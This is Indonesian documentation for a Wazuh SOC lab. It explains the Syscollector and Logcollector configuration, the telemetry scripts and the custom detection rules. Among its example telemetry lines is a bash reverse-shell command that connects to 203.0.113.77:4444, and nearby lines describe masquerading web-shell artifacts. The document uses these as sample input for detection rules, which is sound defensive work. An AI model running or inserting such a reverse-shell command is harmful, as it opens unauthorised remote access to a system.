# Syscollector & Logcollector — Konfigurasi Detail (Wazuh 4.14.5)

Dokumen ini menjelaskan secara rinci dua modul pengumpulan data pada agent
`shared-hosting` dan `multi-site`:

| Modul | Fungsi | Tujuan di Indexer |
|-------|--------|-------------------|
| **Syscollector** | Inventori berkala: proses, port/socket, paket, OS, hardware, jaringan, user & group | `wazuh-states-inventory-*` |
| **Logcollector** | Membaca file log & menjalankan perintah telemetry, lalu mengirim baris ke manager | `wazuh-alerts-*` (setelah decoder + rule) |

> **Penting:** data syscollector **tidak** masuk `wazuh-alerts-*`. Untuk melihat
> inventori proses & koneksi ESTABLISHED, pakai index pattern
> `wazuh-states-inventory-*` di Discover/Dev Tools. Untuk alert (deteksi),
> pakai `wazuh-alerts-*` yang dihasilkan rule kustom `100060–100105`.

---

## 1. Syscollector

Konfigurasi ada di [wazuh-agent-shared.conf](../wazuh-agent-shared.conf) dan
[wazuh-agent-multisite.conf](../wazuh-agent-multisite.conf) pada blok
`<wodle name="syscollector">`:

```xml
<wodle name="syscollector">
  <disabled>no</disabled>
  <interval>5m</interval>
  <scan_on_start>yes</scan_on_start>
  <hardware>yes</hardware>
  <os>yes</os>
  <network>yes</network>
  <packages>yes</packages>
  <ports all="yes">yes</ports>
  <processes>yes</processes>
  <users>yes</users>
  <groups>yes</groups>
  <services>no</services>
  <hotfixes>no</hotfixes>
  <browser_extensions>no</browser_extensions>
  <synchronization>
    <max_eps>10</max_eps>
  </synchronization>
</wodle>
```

### Arti setiap opsi

| Opsi | Nilai | Alasan |
|------|-------|--------|
| `disabled` | `no` | Aktifkan modul |
| `interval` | `5m` | Scan tiap 5 menit (default 1 jam terlalu lambat untuk observasi lab) |
| `scan_on_start` | `yes` | Langsung kirim inventori saat agent start |
| `hardware`, `os`, `network`, `packages` | `yes` | Inventori dasar host & paket terpasang |
| `ports all="yes"` | `yes` | **Wajib untuk outbound ESTABLISHED**: `all="yes"` mengambil seluruh socket TCP/UDP dari `/proc/net/tcp`, bukan hanya `LISTEN`; state `TCP_ESTABLISHED` dipetakan menjadi `"established"` |
| `processes` | `yes` | Mengambil `pid`, `ppid`, `name`, `args`, `command_line`, `start`, `stime`, `utime` |
| `users`, `groups` | `yes` | Akun & group lokal (`/etc/passwd`, `/etc/group`) |
| `services`, `hotfixes`, `browser_extensions` | `no` | Tidak relevan di container Ubuntu tanpa systemd/Windows/browser |
| `synchronization/max_eps` | `10` | Batasi laju event sinkronisasi inventori ke manager agar ringan |

### Index & field yang dihasilkan

Diverifikasi dari template resmi Wazuh v4.14.5
(`src/wazuh_modules/inventory_harvester/indexer/template/`):

| Index | Field penting | Contoh query KQL |
|-------|---------------|------------------|
| `wazuh-states-inventory-processes` | `process.pid`, `process.parent.pid`, `process.name`, `process.args`, `process.command_line`, `process.start`, `process.state` | `process.name : "apache2"` |
| `wazuh-states-inventory-ports` | `interface.state`, `source.ip`, `source.port`, `destination.ip`, `destination.port`, `network.transport`, `process.name`, `process.pid` | `interface.state : "established" AND destination.port : 4444` |
| `wazuh-states-inventory-packages` | `package.name`, `package.version` | `package.name : "wazuh-agent"` |
| `wazuh-states-inventory-networks`, `-hardware`, `-system`, `-users`, `-groups` | Inventori pendukung | `agent.name : "shared-hosting"` |

**Contoh Dev Tools — koneksi outbound ESTABLISHED ke IP publik:**

```
GET wazuh-states-inventory-ports/_search
{
  "size": 50,
  "query": {
    "bool": {
      "must": [
        {"term": {"interface.state": "established"}},
        {"term": {"network.transport": "tcp"}}
      ],
      "must_not": [
        {"terms": {"destination.ip": ["127.0.0.1", "172.23.0.2"]}}
      ]
    }
  },
  "_source": ["agent.name", "source.ip", "source.port", "destination.ip",
              "destination.port", "interface.state", "process.name", "process.pid"]
}
```

---

## 2. Logcollector

Logcollector membaca **file** (`<location>`) dan **output perintah** (`<command>`).
Setiap baris dikirim ke analysisd → dicocokkan decoder di
[local_decoder.xml](../config/wazuh_manager/local_decoder.xml) → dievaluasi rule di
[local_rules.xml](../config/wazuh_manager/local_rules.xml).

### Opsi `<localfile>` yang dipakai

| Opsi | Fungsi |
|------|--------|
| `<location>` | Path file (mendukung wildcard `*`). File yang belum ada dilewati dengan aman, dibaca begitu dibuat |
| `<command>` | Perintah yang dijalankan berkala; **hanya diperbolehkan** bila `logcollector.remote_commands=1` jika berasal dari `agent.conf` group |
| `<log_format>` | `syslog`, `apache`, `command`, `json`, `full_command`, dll. `command` memancarkan **satu event per baris output** |
| `<frequency>` | Interval baca/jalankan dalam detik (atau `hourly` / `daily`) |
| `<only-future-events>` | `yes` = hanya baris baru setelah file dibuka; `no` = ikut membaca isi yang sudah ada saat start/restart (dipakai untuk file simulasi injector) |
| `<label key="...">` | Metadata tambahan pada event, mis. `log_source`, `domain`; memudahkan filter asal log |
| `<out_format>`, `<target>`, `<alias>` | Opsi lanjutan untuk format keluaran, tujuan pengiriman, dan nama alias (tidak dipakai di lab ini) |
| `<ignore>`, `<exclude>`, `<restrict>`, `<filter>` | Filter regex baris untuk menekan noise (bisa ditambahkan sesuai kebutuhan) |

### Daftar sumber log di `shared-hosting`

| Sumber | Format | Frequency | Label `log_source` | Decoder / Rule |
|--------|--------|-----------|--------------------|----------------|
| `/home/domain{1..5}.ac.id/logs/access.log` | `apache` | 10s | `apache_access`, `domain=...` | `apache-vhost` → 100034, 100040–100044, 100050–100051, 100057, 100104 |
| `/home/domain{1..5}.ac.id/logs/error.log` | `apache` | 10s | `apache_error`, `domain=...` | native apache-errorlog |
| `/var/log/auth.log` | `syslog` | 10s | `system_auth` | native sshd/sudo/su → 100055, 100056 |
| `/var/ossec/logs/active-responses.log` | `syslog` | 10s | `agent_internal` | native |
| `/usr/local/bin/collect-telemetry.sh processes` | `command` | 60s | `host_processes` | `linux-process` → 100059, 100070–100073, 100091–100092, 100102–100103 |
| `/usr/local/bin/collect-telemetry.sh outbound` | `command` | 60s | `outbound_established` | `outbound-established` → 100080–100083, 100093 |
| `/usr/local/bin/collect-telemetry.sh artifacts` | `command` | 60s | `host_artifacts` | `host-artifact` → 100090, 100100–100101 |
| `/var/log/soc-telemetry.log` | `syslog` | 10s | `injector_telemetry` | `linux-process`, `outbound-established`, `host-artifact` |
| `/var/log/panels/cyberpanel.log` | `syslog` | 10s | `cyberpanel` | `cyberpanel-log` → 100060, 100061, 100064 |
| `/var/log/panels/aapanel.log` | `syslog` | 10s | `aapanel` | `aapanel-log` → 100062–100064 |
| `/usr/local/lscp/logs/{access,error}.log`, `/usr/local/lscp/cyberpanel/logs/access.log` | `apache` / `syslog` | 60s | `cyberpanel_*` | path CyberPanel nyata |
| `/www/server/panel/logs/{request,error}.log`, `/www/wwwlogs/{access,error}.log` | `syslog` / `apache` | 60s | `aapanel_*` | path aaPanel nyata |

`multi-site` memakai daftar yang sama, dengan Apache log terpusat di
`/home/labs.ac.id/logs/{access,error}.log` (label `domain=labs.ac.id`).

### Telemetry nyata via `<command>`

[collect-telemetry.sh](../collect-telemetry.sh) dipasang ke kedua agent
(`/usr/local/bin/collect-telemetry.sh`) bersama paket `procps` (`ps`) dan
`iproute2` (`ss`). Mode `artifacts` hanya memakai `/proc`, `stat`, `od`, dan
`grep` (coreutils). Logcollector menjalankan ketiga mode tiap 60 detik:

```xml
<localfile>
  <log_format>command</log_format>
  <command>/usr/local/bin/collect-telemetry.sh processes</command>
  <frequency>60</frequency>
  <label key="log_source">host_processes</label>
</localfile>
<localfile>
  <log_format>command</log_format>
  <command>/usr/local/bin/collect-telemetry.sh outbound</command>
  <frequency>60</frequency>
  <label key="log_source">outbound_established</label>
</localfile>
<localfile>
  <log_format>command</log_format>
  <command>/usr/local/bin/collect-telemetry.sh artifacts</command>
  <frequency>60</frequency>
  <label key="log_source">host_artifacts</label>
</localfile>
```

| Mode | Sumber nyata | Indikator yang dideteksi |
|------|--------------|--------------------------|
| `processes` | `ps -eo pid,ppid,user,comm,args` | reverse shell, miner, interpreter web user, payload in-memory / menyamar (100059, 100070–100073, 100091–100092, 100102–100103) |
| `outbound` | `ss -tnH state established` + `ps` | port C2, web user ke IP publik, beaconing, interpreter fileless (100080–100083, 100093) |
| `artifacts` | `readlink /proc/<pid>/exe`, `/proc/<pid>/maps`, `stat`, `od` pada webroot | `deleted_exe`, `memfd`, `shm_exec` (fileless) dan `confusable_name`, `double_ext`, `hidden_exec`, `elf_masquerade` (masquerading) → 100090, 100100–100101 |

Contoh baris yang dihasilkan dan langsung cocok dengan decoder kustom:

```text
PROC pid=4210 ppid=4199 user=www-data comm=bash args="bash -i >& /dev/tcp/203.0.113.77/4444 0>&1"
OUTBOUND user=www-data srcip=172.23.0.10 srcport=48322 dstip=203.0.113.77 dstport=4444 state=ESTABLISHED pid=4210 comm=bash
HOSTART type=deleted_exe pid=4401 user=www-data comm=php path=/usr/bin/php_(deleted)
HOSTART type=confusable_name pid=4404 user=root comm=kworker path=/tmp/.kworker/elf
HOSTART type=double_ext pid=0 user=unknown comm=webfile path=/home/domain1.ac.id/public_html/wp-content/uploads/logo.jpg.php
```

Decoder memetakan ke `data.proc_*` (proses), `data.dstip`, `data.dstport`,
`data.conn_state`, `data.proc_user`, `data.proc_comm` (outbound), dan
`data.artifact_type`, `data.artifact_path`, `data.proc_pid`, `data.proc_user`,
`data.proc_comm` (artifact), sehingga rule `100059`, `100070–100073`,
`100080–100083`, `100090–100094`, `100100–100105` berfungsi baik pada data
**nyata** maupun **simulasi injector**.

### Keamanan eksekusi perintah

`config/wazuh_agent/local_internal_options.conf` (di-mount ke kedua agent)
berisi:

```text
sca.remote_commands=1
logcollector.remote_commands=1
```

Keduanya **default `0`** di Wazuh 4.14.5. Tanpa `logcollector.remote_commands=1`,
`<command>` yang datang dari `agent.conf` group akan ditolak agent; tanpa
`sca.remote_commands=1`, seluruh check `c:` pada SCA remote policy berstatus
`INVALID`. Aktifkan hanya bila manager & policy berada di bawah kendali penuh,
karena opsi ini mengizinkan manager menjalankan perintah di agent.

---

## 3. Tuning & Troubleshooting

| Gejala | Pemeriksaan |
|--------|-------------|
| File panel tidak terbaca | Pastikan path sesuai instalasi panel; jalankan `docker exec shared-hosting ls -l <path>` |
| Command telemetry kosong | Cek `docker exec shared-hosting /usr/local/bin/collect-telemetry.sh processes`, `... outbound`, `... artifacts`; pastikan `ps`/`ss` ada |
| `<command>` dari group diabaikan | Cek `logcollector.remote_commands=1` di `/var/ossec/etc/local_internal_options.conf` agent |
| Alert `PROC`/`OUTBOUND`/`HOSTART` tidak muncul | Uji baris dengan `wazuh-logtest` di manager; cek `<decoded_as>` di `local_decoder.xml` |
| Inventory proses/port kosong | Cek `<ports all="yes">yes</ports>`, `<processes>yes</processes>`, `<interval>` dan log `wazuh-modulesd:syscollector` di `/var/ossec/logs/ossec.log` |
| Terlalu banyak alert dari telemetry nyata | Naikkan `<frequency>` command (mis. `300`) atau tambah `<ignore>` regex pada `<localfile>` |

Lihat juga modul [14-process-panel-outbound](../learning/14-process-panel-outbound/README.md)
dan [15-fileless-masquerade](../learning/15-fileless-masquerade/README.md)
untuk contoh query Dashboard dari ketiga mode telemetry ini.
